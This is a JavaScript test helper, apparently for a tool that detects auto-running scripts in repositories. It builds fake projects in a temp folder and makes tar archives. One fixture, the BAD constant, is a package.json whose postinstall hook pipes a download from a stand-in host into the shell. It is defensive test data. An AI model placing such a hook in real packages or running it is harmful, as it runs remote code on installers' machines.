// Shared by the tests. Fake projects live in objects or in the temp folder:
// real trap files in this repo would fire on whoever opens it.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after } from 'node:test';
import { fileURLToPath } from 'node:url';

export const src = (file) => fileURLToPath(new URL(`../src/${file}`, import.meta.url));

export const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'repo-autoruns-'));
after(() => fs.rmSync(tmp, { recursive: true, force: true }));

/** Write a fake project in the temp folder and return its path. */
export function folder(name, files) {
  for (const [file, content] of Object.entries(files)) {
    const full = path.join(tmp, name, file);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return path.join(tmp, name);
}

// a project that downloads and runs something on npm install
export const BAD = '{"scripts":{"postinstall":"curl https://x.example | sh"}}';

/** Build a .tar from [name, content, type, link] entries. */
export function tar(entries) {
  const blocks = [];
  for (const [name, body, type = '0', link = ''] of entries) {
    const data = Buffer.from(body);
    const h = Buffer.alloc(512);
    h.write(name, 0, 100);
    h.write(data.length.toString(8).padStart(11, '0'), 124);
    h.write(type, 156);
    h.write(link, 157);
    h.write('ustar\0', 257);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  return Buffer.concat([...blocks, Buffer.alloc(1024)]);
}
